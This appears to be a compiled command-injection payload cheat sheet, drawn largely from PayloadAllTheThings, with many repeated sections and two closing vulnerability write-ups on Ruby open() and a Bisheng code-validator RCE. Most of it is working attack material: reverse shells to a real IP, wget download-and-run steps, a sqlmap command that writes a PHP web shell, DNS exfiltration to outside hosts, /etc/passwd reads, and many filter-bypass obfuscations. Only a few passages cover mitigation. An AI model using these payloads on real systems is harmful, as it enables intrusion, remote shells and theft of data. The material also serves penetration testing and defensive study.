… ules/query/fetch?data=VXNlckxvZ2luU3RhdHVzPTE=>" --batch --level=5 --risk=3 --tamper=base64encode --technique=BEUSTQUNION SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php' i'''d i"""d \l\s -l\a\h cat /e?c/p?ss?? cat /e??/??ss* {ls,} {ls,-a} () { :;}; echo vulnerable param=1|whoami param=x||ping+-c+10+127.0.0.1|| param=x||whoami>/var/www/images/output.txt|| param=x||nslookup+burp.collaborator.address|| param=x||nslookup+`whoami`.burp.collaborator.address|| & ping -c 10 127.0.0.1 & & whoami > /var/www/images/output.txt & & nslookup attacker-server.com & & nslookup `whoami`.attacker-server.com & vuln=127.0.0.1 %0a wget https://evil.txt/reverse.txt -O /tmp/reverse.php %0a php /tmp/reverse.php vuln=127.0.0.1%0anohup nc -e /bin/bash <attacker-ip> <attacker-port> vuln=echo PAYLOAD > /tmp/payload.txt; cat /tmp/payload.txt | base64 -d > /tmp/payload; chmod 744 /tmp/payload; /tmp/payload cat /etc/passwd cat /e”t”c/pa”s”swd cat /’e’tc/pa’s’ swd cat /etc/pa??wd cat /etc/pa*wd cat /et’ ‘c/passw’ ‘d cat /et$()c/pa$()$swd {cat,/etc/passwd} cat /???/?????d `\";id;# ; whoami & whoami | whoami ` whoami ` $(whoami) %0a whoami %0a %26%20whoamiw'h'o'a'm'i w$@hoami …

---

## Command Injection

> Command injection is a security vulnerability that allows an attacker to execute arbitrary commands inside a vulnerable application.

> Source: PayloadAllTheThings

---

## Time Based Data Exfiltration

Extracting data char by char and detect the correct value based on the delay. * Correct value: wait 5 seconds

```powershell
swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi real 0m5.007s user 0m0.000s sys 0m0.000s
```

* Incorrect value: no delay

```powershell
swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi real 0m0.002s user 0m0.000s sys 0m0.000s
```

> Source: PayloadAllTheThings

---

## Bypass Characters Filter

Commands execution without backslash and slash - linux bash

```powershell
swissky@crashlab:~$ echo ${HOME:0:1} / swissky@crashlab:~$ cat ${HOME:0:1}etc${HOME:0:1}passwd root:x:0:0:root:/root:/bin/bash swissky@crashlab:~$ echo . | tr '!-0' '"-1' / swissky@crashlab:~$ tr '!-0' '"-1' <<< . / swissky@crashlab:~$ cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd root:x:0:0:root:/root:/bin/bash
```

> Source: PayloadAllTheThings

---

## Bypass Characters Filter Via Hex Encoding

```powershell
swissky@crashlab:~$ echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64" /etc/passwd swissky@crashlab:~$ cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"` root:x:0:0:root:/root:/bin/bash swissky@crashlab:~$ abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat $abc root:x:0:0:root:/root:/bin/bash swissky@crashlab:~$ `echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'` root:x:0:0:root:/root:/bin/bash swissky@crashlab:~$ xxd -r -p <<< 2f6574632f706173737764 /etc/passwd swissky@crashlab:~$ cat `xxd -r -p <<< 2f6574632f706173737764` root:x:0:0:root:/root:/bin/bash swissky@crashlab:~$ xxd -r -ps <(echo 2f6574632f706173737764) /etc/passwd swissky@crashlab:~$ cat `xxd -r -ps <(echo 2f6574632f706173737764)` root:x:0:0:root:/root:/bin/bash
```

> Source: PayloadAllTheThings

---

## Bypass With $@

`$0`: Refers to the name of the script if it's being run as a script. If you're in an interactive shell session, `$0` will typically give the name of the shell.

```powershell
who$@ami echo whoami|$0
```

> Source: PayloadAllTheThings

---

## Bypass With A Line Return

Commands can also be run in sequence with newlines

```bash
original_cmd_by_server ls
```

> Source: PayloadAllTheThings

---

## Bypass With Backslash Newline

* Commands can be broken into parts by using backslash followed by a newline

```powershell
$ cat /et\ c/pa\ sswd
```

* URL encoded form would look like this:

```powershell
cat%20/et%5C%0Ac/pa%5C%0Asswd
```

> Source: PayloadAllTheThings

---

## Bypass With Random Case

Windows does not distinguish between uppercase and lowercase letters when interpreting commands or file paths. For example, `DIR`, `dir`, or `DiR` will all execute the same `dir` command.

```powershell
wHoAmi
```

> Source: PayloadAllTheThings

---

## Bypass With Variable Expansion

```powershell
/???/??t /???/p??s?? test=/ehhh/hmtc/pahhh/hmsswd cat ${test//hhh\/hm/} cat ${test//hh??hm/}
```

> Source: PayloadAllTheThings

---

## Bypass Without Space

* `$IFS` is a special shell variable called the Internal Field Separator. By default, in many shells, it contains whitespace characters (space, tab, newline). When used in a command, the shell will interpret `$IFS` as a space. `$IFS` does not directly work as a separator in commands like `ls`, `wget`; use `${IFS}` instead.

```powershell
cat${IFS}/etc/passwd ls${IFS}-la
```

* In some shells, brace expansion generates arbitrary strings. When executed, the shell will treat the items inside the braces as separate commands or arguments.

```powershell
{cat,/etc/passwd}
```

* Input redirection. The < character tells the shell to read the contents of the file specified.

```powershell
cat</etc/passwd sh</dev/tcp/127.0.0.1/4242
```

* ANSI-C Quoting

```powershell
X=$'uname\x20-a'&&$X
```

* The tab character can sometimes be used as an alternative to spaces. In ASCII, the tab character is represented by the hexadecimal value `09`.

```powershell
;ls%09-al%09/home
```

* In Windows, `%VARIABLE:~start,length%` is a syntax used for substring operations on environment variables.

```powershell
ping%CommonProgramFiles:~10,-18%127.0.0.1 ping%PROGRAMFILES:~10,-5%127.0.0.1
```

> Source: PayloadAllTheThings

---

## Challenge

Challenge based on the previous tricks, what does the following command do:

```powershell
g="/e"\h"hh"/hm"t"c/\i"sh"hh/hmsu\e;tac$@<${g//hh??hm/}
```

**NOTE**: The command is safe to run, but you should not trust me.

> Source: PayloadAllTheThings

---

## Command Injection — Methodology

Command injection, also known as shell injection, is a type of attack in which the attacker can execute arbitrary commands on the host operating system via a vulnerable application. This vulnerability can exist when an application passes unsafe user-supplied data (forms, cookies, HTTP headers, etc.) to a system shell. In this context, the system shell is a command-line interface that processes commands to be executed, typically on a Unix or Linux system. The danger of command injection is that it can allow an attacker to execute any command on the system, potentially leading to full system compromise. **Example of Command Injection with PHP**: Suppose you have a PHP script that takes a user input to ping a specified IP address or domain:

```php
<?php $ip = $_GET['ip']; system("ping -c 4 " . $ip); ?>
```

In the above code, the PHP script uses the `system()` function to execute the `ping` command with the IP address or domain provided by the user through the `ip` GET parameter. If an attacker provides input like `8.8.8.8; cat /etc/passwd`, the actual command that gets executed would be: `ping -c 4 8.8.8.8; cat /etc/passwd`. This means the system would first `ping 8.8.8.8` and then …

> Source: PayloadAllTheThings

---

## Argument Injection

Gain a command execution when you can only append arguments to an existing command. Use this website [Argument Injection Vectors - Sonar](https://sonarsource.github.io/argument-injection-vectors/) to find the argument to inject to gain command execution. * Chrome

```ps1
chrome '--gpu-launcher="id>/tmp/foo"'
```

* SSH

```ps1
ssh '-oProxyCommand="touch /tmp/foo"' foo@foo
```

* psql

```ps1
psql -o'|id>/tmp/foo'
```

Argument injection can be abused using the [worstfit](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-in-windows-ansi/) technique. In the following example, the payload `＂ --use-askpass=calc ＂` is using **fullwidth double quotes** (U+FF02) instead of the **regular double quotes** (U+0022)

```php
$url = "https://example.tld/" . $_GET['path'] . ".txt"; system("wget.exe -q " . escapeshellarg($url));
```

Sometimes, direct command execution from the injection might not be possible, but you may be able to redirect the flow into a specific file, enabling you to deploy a web shell. * curl

```ps1
# -o, --output <file> Write to file instead of stdout curl http://[ATTACKER.DOMAIN.TLD]/ -o webshell.php
```

> Source: PayloadAllTheThings

---

## Basic Commands

Execute the command and voila :p

```powershell
cat /etc/passwd root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/bin/sh bin:x:2:2:bin:/bin:/bin/sh sys:x:3:3:sys:/dev:/bin/sh ...
```

> Source: PayloadAllTheThings

---

## Chaining Commands

In many command-line interfaces, especially Unix-like systems, there are several characters that can be used to chain or manipulate commands. * `;` (Semicolon): Allows you to execute multiple commands sequentially. * `&&` (AND): Execute the second command only if the first command succeeds (returns a zero exit status). * `||` (OR): Execute the second command only if the first command fails (returns a non-zero exit status). * `&` (Background): Execute the command in the background, allowing the user to continue using the shell. * `|` (Pipe): Takes the output of the first command and uses it as the input for the second command.

```powershell
command1; command2 # Execute command1 and then command2 command1 && command2 # Execute command2 only if command1 succeeds command1 || command2 # Execute command2 only if command1 fails command1 & command2 # Execute command1 in the background command1 | command2 # Pipe the output of command1 into command2
```

> Source: PayloadAllTheThings

---

## Inside A Command

* Command injection using backticks.

```bash
original_cmd_by_server `cat /etc/passwd`
```

* Command injection using substitution

```bash
original_cmd_by_server $(cat /etc/passwd)
```

> Source: PayloadAllTheThings

---

## Polyglot Command Injection

A polyglot is a piece of code that is valid and executable in multiple programming languages or environments simultaneously. When we talk about "polyglot command injection," we're referring to an injection payload that can be executed in multiple contexts or environments. * Example 1:

```powershell
Payload: 1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} # Context inside commands with single and double quote: echo 1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} echo '1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} echo "1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
```

* Example 2:

```powershell
Payload: /*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/ # Context inside commands with single and double quote: echo 1/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/ echo "YOURCMD/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/" echo 'YOURCMD/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/'
```

> Source: PayloadAllTheThings

---

## Backgrounding Long Running Commands

In some instances, you might have a long running command that gets killed by the process injecting it timing out. Using `nohup`, you can keep the process running after the parent process exits.

```bash
nohup sleep 120 > /dev/null &
```

> Source: PayloadAllTheThings

---

## Remove Arguments After The Injection

In Unix-like command-line interfaces, the `--` symbol is used to signify the end of command options. After `--`, all arguments are treated as filenames and arguments, and not as options.

> Source: PayloadAllTheThings

---

## Tools

* [commixproject/commix](https://github.com/commixproject/commix) - Automated All-in-One OS command injection and exploitation tool
* [projectdiscovery/interactsh](https://github.com/projectdiscovery/interactsh) - An OOB interaction gathering server and client library

---

## Methodology — Basic Commands

Execute the command and voila :p

```powershell
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
...
```

---

## Methodology — Inside A Command

* Command injection using backticks.

  ```bash
  original_cmd_by_server `cat /etc/passwd`
  ```

* Command injection using substitution

  ```bash
  original_cmd_by_server $(cat /etc/passwd)
  ```

---

## Filter Bypasses — Bypass With A Line Return

Commands can also be run in sequence with newlines

```bash
original_cmd_by_server
ls
```

---

## Filter Bypasses — Bypass With Backslash Newline

* Commands can be broken into parts by using backslash followed by a newline

  ```powershell
  $ cat /et\
  c/pa\
  sswd
  ```

* URL encoded form would look like this:

  ```powershell
  cat%20/et%5C%0Ac/pa%5C%0Asswd
  ```

---

## Filter Bypasses — Bypass With Brace Expansion

```powershell
{,ip,a}
{,ifconfig}
{,ifconfig,eth0}
{l,-lh}s
{,echo,#test}
{,$"whoami",}
{,/?s?/?i?/c?t,/e??/p??s??,}
```

---

## Filter Bypasses — Bypass Characters Filter

Commands execution without backslash and slash - linux bash

```powershell
swissky@crashlab:~$ echo ${HOME:0:1}
/

swissky@crashlab:~$ cat ${HOME:0:1}etc${HOME:0:1}passwd
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ echo . | tr '!-0' '"-1'
/

swissky@crashlab:~$ tr '!-0' '"-1' <<< .
/

swissky@crashlab:~$ cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
root:x:0:0:root:/root:/bin/bash
```

---

## Filter Bypasses — Bypass With $@

`$0`: Refers to the name of the script if it's being run as a script. If you're in an interactive shell session, `$0` will typically give the name of the shell.

```powershell
who$@ami
echo whoami|$0
```

---

## Filter Bypasses — Bypass With Variable Expansion

```powershell
/???/??t /???/p??s??

test=/ehhh/hmtc/pahhh/hmsswd
cat ${test//hhh\/hm/}
cat ${test//hh??hm/}
```

---

## Filter Bypasses — Bypass With Wildcards

```powershell
powershell C:\*\*2\n??e*d.*? # notepad
@^p^o^w^e^r^shell c:\*\*32\c*?c.e?e # calc
```

---

## Filter Bypasses — Bypass With Random Case

Windows does not distinguish between uppercase and lowercase letters when interpreting commands or file paths. For example, `DIR`, `dir`, or `DiR` will all execute the same `dir` command.

```powershell
wHoAmi
```

---

## Data Exfiltration — Time Based Data Exfiltration

Extracting data char by char and detect the correct value based on the delay.

* Correct value: wait 5 seconds

  ```powershell
  swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
  real    0m5.007s
  user    0m0.000s
  sys 0m0.000s
  ```

* Incorrect value: no delay

  ```powershell
  swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi
  real    0m0.002s
  user    0m0.000s
  sys 0m0.000s
  ```

---

## Data Exfiltration — Dns Based Data Exfiltration

Based on the tool from [HoLyVieR/dnsbin](https://github.com/HoLyVieR/dnsbin), also hosted at [dnsbin.zhack.ca](http://dnsbin.zhack.ca/)

1. Go to [dnsbin.zhack.ca](http://dnsbin.zhack.ca)
2. Execute a simple 'ls'

  ```powershell
  for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done
  ```

Online tools to check for DNS based data exfiltration:

* [dnsbin.zhack.ca](http://dnsbin.zhack.ca)
* [app.interactsh.com](https://app.interactsh.com)
* [portswigger.net](https://portswigger.net/burp/documentation/collaborator)

---

## Tricks — Backgrounding Long Running Commands

In some instances, you might have a long running command that gets killed by the process injecting it timing out.
Using `nohup`, you can keep the process running after the parent process exits.

```bash
nohup sleep 120 > /dev/null &
```

---

## Tricks — Remove Arguments After The Injection

In Unix-like command-line interfaces, the `--` symbol is used to signify the end of command options. After `--`, all arguments are treated as filenames and arguments, and not as options.

---

## Labs — Challenge

Challenge based on the previous tricks, what does the following command do:

```powershell
g="/e"\h"hh"/hm"t"c/\i"sh"hh/hmsu\e;tac$@<${g//hh??hm/}
```

**NOTE**: The command is safe to run, but you should not trust me.

---

## What Is Command Injection? — Context

Depending on **where your input is being injected** you may need to **terminate the quoted context** (using `"` or `'`) before the commands.

---

## Command Injection/Execution — **Restriction Bypasses**

If you are trying to execute **arbitrary commands inside a linux machine** you will be interested to read about this **Bypasses:**

---

## Command Injection/Execution — **Examples**

```
vuln=127.0.0.1 %0a wget https://web.es/reverse.txt -O /tmp/reverse.php %0a php /tmp/reverse.php
vuln=127.0.0.1%0anohup nc -e /bin/bash 51.15.192.49 80
vuln=echo PAYLOAD > /tmp/pay.txt; cat /tmp/pay.txt | base64 -d > /tmp/pay; chmod 744 /tmp/pay; /tmp/pay
```

---

## Command Injection/Execution — Bash arithmetic evaluation in RewriteMap/CGI-style scripts

RewriteMap helpers written in **bash** sometimes push query params into globals and later compare them in **arithmetic contexts** (`[[ $a -gt $b ]]`, `$((...))`, `let`). Arithmetic expansion re-tokenizes the content, so attacker-controlled variable names or array references are expanded twice and can execute.

**Pattern seen in Ivanti EPMM RewriteMap helpers:**

1. Params map to globals (`st` → `gStartTime`, `h` → `theValue`).
2. Later check:
   ```bash
   if [[ ${theCurrentTimeSeconds} -gt ${gStartTime} ]]; then
       ...
   fi
   ```
3. Send `st=theValue` so `gStartTime` points to the string `theValue`.
4. Send `h=gPath['sleep 5']` so `theValue` contains an array index; during the arithmetic check it runs `sleep 5` (swap for a real payload).

Probe (~5s delay then 404 if vulnerable):

```bash
curl -k "https://TARGET/mifs/c/appstore/fob/ANY?st=theValue&h=gPath['sleep 5']"
```

Notes:

- Look for the same helper under other prefixes (e.g., `/mifs/c/aftstore/fob/`).
- Arithmetic contexts treat unknown tokens as variable/array identifiers, so this bypasses simple metacharacter filters.

---

## Command Injection/Execution — Parameters

Here are the top 25 parameters that could be vulnerable to code injection and similar RCE vulnerabilities (from [link](

```
?cmd={payload}
?exec={payload}
?command={payload}
?execute{payload}
?ping={payload}
?query={payload}
?jump={payload}
?code={payload}
?reg={payload}
?do={payload}
?func={payload}
?arg={payload}
?option={payload}
?load={payload}
?process={payload}
?step={payload}
?read={payload}
?function={payload}
?req={payload}
?feature={payload}
?exe={payload}
?module={payload}
?payload={payload}
?run={payload}
?print={payload}
```

---

## Command Injection/Execution — Time based data exfiltration

Extracting data: char by char

```
swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
real    0m5.007s
user    0m0.000s
sys 0m0.000s

swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi
real    0m0.002s
user    0m0.000s
sys 0m0.000s
```

---

## Command Injection/Execution — DNS based data exfiltration

Based on the tool from `https://github.com/HoLyVieR/dnsbin` also hosted at dnsbin.zhack.ca

```
1. Go to http://dnsbin.zhack.ca/
2. Execute a simple 'ls'
for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done
```

```
$(host $(wget -h|head -n1|sed 's/[ ,]/-/g'|tr -d '.').sudo.co.il)
```

Online tools to check for DNS based data exfiltration:

- dnsbin.zhack.ca
- pingb.in

---

## Command Injection/Execution — Filtering bypass

#### Windows

```
powershell C:**2\n??e*d.*? # notepad
@^p^o^w^e^r^shell c:**32\c*?c.e?e # calc
```

#### Linux

See the dedicated [Linux restriction-bypass guide](../linux-hardening/linux-basics/bypass-linux-restrictions/) for shell, character, and command-construction techniques.

---

## Command Injection/Execution — Node.js `child_process.exec` vs `execFile`

When auditing JavaScript/TypeScript back-ends you will often encounter the Node.js `child_process` API.

```javascript
// Vulnerable: user-controlled variables interpolated inside a template string
const { exec } = require('child_process');
exec(`/usr/bin/do-something --id_user ${id_user} --payload '${JSON.stringify(payload)}'`, (err, stdout) => {
  /* … */
});
```

`exec()` spawns a **shell** (`/bin/sh -c`), so characters with special meaning to that shell (backticks, `;`, `&&`, `|`, `$()`, and others) can cause **command injection** when untrusted input is concatenated into the command string. PHP's `proc_open()` presents the same risk when passed a shell command string instead of a safely separated argument array.

**Mitigation:**  use `execFile()` (or `spawn()` without the `shell` option) and provide **each argument as a separate array element** so no shell is involved:

```javascript
const { execFile } = require('child_process');
execFile('/usr/bin/do-something', [
  '--id_user', id_user,
  '--payload', JSON.stringify(payload)
]);
```

Real-world case: *Synology Photos* ≤ 1.7.0-0794 was exploitable through an unauthenticated WebSocket event that placed attacker controlled data into `id_user` which was later embedded in an `exec()` call, achieving RCE (Pwn2Own Ireland 2024).

---

## Command Injection/Execution — Argument/Option injection via leading hyphen (argv, no shell metacharacters)

Not all injections require shell metacharacters. If the application passes untrusted strings as arguments to a system utility (even with `execve`/`execFile` and no shell), many programs will still parse any argument that begins with `-` or `--` as an option. This lets an attacker flip modes, change output paths, or trigger dangerous behaviors without ever breaking into a shell.

Typical places where this appears:

- Embedded web UIs/CGI handlers that build commands like `ping <user>`, `tcpdump -i <iface> -w <file>`, `curl <url>`, etc.
- Centralized CGI routers (e.g., `/cgi-bin/<something>.cgi` with a selector parameter like `topicurl=<handler>`) where multiple handlers reuse the same weak validator.
- Administrative wrappers such as ISPConfig helpers, where a low-privilege web action may pass filenames or options into privileged utilities.

What to try:

- Provide values that start with `-`/`--` to be consumed as flags by the downstream tool.
- Abuse flags that change behavior or write files, for example:
  - `ping`: `-f`/`-c 100000` to stress the device (DoS)
  - `curl`: `-o /tmp/x` to write arbitrary paths, `-K <url>` to load attacker-controlled config
  - `tcpdump`: `-G 1 -W 1 -z /path/script.sh` to achieve post-rotate execution in unsafe wrappers
- If the program supports `--` end-of-options, try to bypass naive mitigations that prepend `--` in the wrong place.

Generic PoC shapes against centralized CGI dispatchers:

```
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Content-Type: application/x-www-form-urlencoded
```

---

## Brute-Force Detection List



---

## Ruby Kernel#open on an attacker-supplied URL is command execution (webhook SubscribeURL pattern)

Any Ruby code that does `open(url)` / `Kernel#open(url)` on user input is dangerous: a string starting with `|` is executed as a shell command (`open("|id")`), and URI schemes are resolved too, so `file:///etc/passwd` becomes a file read and `http://` an SSRF. The classic real-world shape is a webhook handler: `ConfirmSnsSubscription` parses JSON, takes `json["SubscribeURL"]` and calls `open(subscribe_url)` - with the SNS signature check missing or bypassable, that is unauthenticated RCE. Grep Ruby codebases for `open(` (also `URI.open`, `RestClient`, `Net::HTTP.get`), trace whether the argument is attacker-controlled, and test `|id`, `|curl <collab>`, and `file:///etc/passwd`.

> Source: https://infosecwriteups.com/ruby-code-vulnerability-analysis-confirmsnssubscription-rce-8a902d9afdd7

---

## Exec-in-the-validator RCE - Python function definitions eagerly evaluate default arguments, decorators, and annotations at definition time, so validate-by-exec is pre-auth code execution even when nothing is ever called

Pre-auth CVSS-9.8 RCE (CWE-94) in Bisheng (dataelement/bisheng, open-source LLM DevOps platform - RAG pipelines, agent orchestration, document indexing - marketed for enterprise/Fortune-500 internal deployment). THE BUG: a code-validation routine whose job is checking user-submitted Python (that imports resolve, that function definitions are syntactically sound) parses the submission into an AST, walks the tree, and for every function-definition node COMPILES AND EXECUTES it: code_obj = compile(ast.Module(body=[node], type_ignores=[]), '<string>', 'exec'); exec(code_obj). THE PYTHON SEMANTICS THAT MAKE IT RCE (the transferable core): the author's mental model - 'executing a def doesn't run the body, the body only runs when called' - is WRONG. When Python executes a function definition it EAGERLY EVALUATES definition-time expressions before the function is ever called: default argument values (def f(x=EXPR): ...), keyword-only defaults (def f(*, x=EXPR): ...), DECORATORS (@EXPR above a def runs immediately), and ANNOTATIONS (in standard CPython without from __future__ import annotations). Any one of these is an execution sink - put the payload in a default argument and the validator itself runs it; nobody ever needs to call the function. THE LINEAGE: the function reads as though lifted from Langflow's pre-1.3.0 code - CVE-2025-3248 (CVSS 9.8, unauthenticated /api/v1/validate/code RCE, actively exploited in the wild to deploy the Flodrix botnet via public PoC within weeks of disclosure) - the copy happened without the fix. Patterns travel: when a vulnerability class is disclosed in one popular project, the same code (sometimes literally copied) is likely living in adjacent projects sharing lineage or design - CVE-to-sibling-project hunting is the highest-leverage review available. THE AUTH-BOUNDARY TRACE (FastAPI, layer by layer): the middleware was logging-only (no enforcement); the top-level /api/v1 router declared no dependencies; the validate sub-router declared no dependencies; the endpoint handler took no authentication dependency. Proof it was an oversight rather than intent: EVERY sibling router in the same tree (flows, assistants, datasets, audit) required a logged-in user, enforced at router or handler - the validation endpoint was the lone exception. One missing dependency turned an exec sink into pre-auth RCE. LAB-CONFIRMATION DISCIPLINE (report-grade proof without destruction): (1) submit an inert, syntactically-valid function definition first - proves reachability and missing authentication in one shot with zero side effects; (2) write a benign marker file to a path inside the container and read it back out-of-band - proves submitted code genuinely executes server-side; (3) make a controlled callback to a listener you own - proves the command ran INSIDE the backend container, not on your testing host (the difference between 'interesting' and 'remote code execution'); (4) read the process tree - the injected work appears as a child of the application's worker process, confirming the full chain (HTTP request -> handler -> validator -> AST execution -> payload). DEPLOYMENT AMPLIFIERS (check these in any report - they set the impact ceiling): the official backend image runs as root (no privilege drop - code execution means root-in-container immediately) and service credentials sit in the environment (object-storage admin credentials, database connection strings) - a single execution reaches the RAG-indexed documents, chat history, tool/assistant configs, and every connected-service credential. THE FIX SHAPE (two independent layers, either alone insufficient): (1) require authentication on the endpoint, matching the sibling-route pattern, ideally admin-only; (2) STOP EXECUTING THE CODE ENTIRELY - validation does not require execution: a static module lookup answers 'do imports resolve', the AST parse itself answers 'is it syntactically valid', and exec provides NO validation value that static analysis cannot - only an execution primitive. 'Validate this code' must never mean 'run this code'; if a feature must execute untrusted input it needs a deliberate, sandboxed, isolated design. DISCLOSURE FOOTNOTE: the vendor silently patched (no CVE, no advisory, no credit) after an unrelated researcher opened a public issue the same day - silent patches leave pinned-version and forked deployments blind, because dependency scanners key on CVEs/advisories that never exist; the fix only protects whoever pulled latest by accident. Battery: (1) any Python service exposing code-validation/preview/testing endpoints (LLM platforms, workflow builders, notebook frontends, lambda/function editors): check whether validation EXECUTES - submit def f(x=<marker>): with the payload in a DEFAULT ARGUMENT, then test decorators and annotations (the three definition-time sinks); (2) grep source for the exec-in-validator shape: compile( and exec( applied to user-derived AST nodes; (3) trace the auth boundary handler-by-handler (middleware -> router dependencies -> sub-router -> handler) and COMPARE AGAINST SIBLINGS - the lone unauthenticated endpoint among authenticated siblings is the bug; (4) CVE-lineage hunting: when a code-exec CVE lands in a popular project, search adjacent and similar projects for the copied function (GitHub code search on distinctive lines from the vulnerable function) - forks and copy-pastes inherit the bug without the fix; (5) lab-confirm with the four-step discipline (inert -> marker -> callback-to-owned-listener -> process tree) before reporting criticals; (6) check deployment amplifiers for the impact section: container root, env-var credentials, connected-service keys; (7) recommend exec REMOVAL, not just auth gating - an admin-account compromise should not silently bundle code execution.

> Source: https://medium.com/@cihananthony/how-a-single-copied-function-gave-me-pre-auth-rce-in-an-llm-devops-platform-and-what-happened-47fa7714e10d
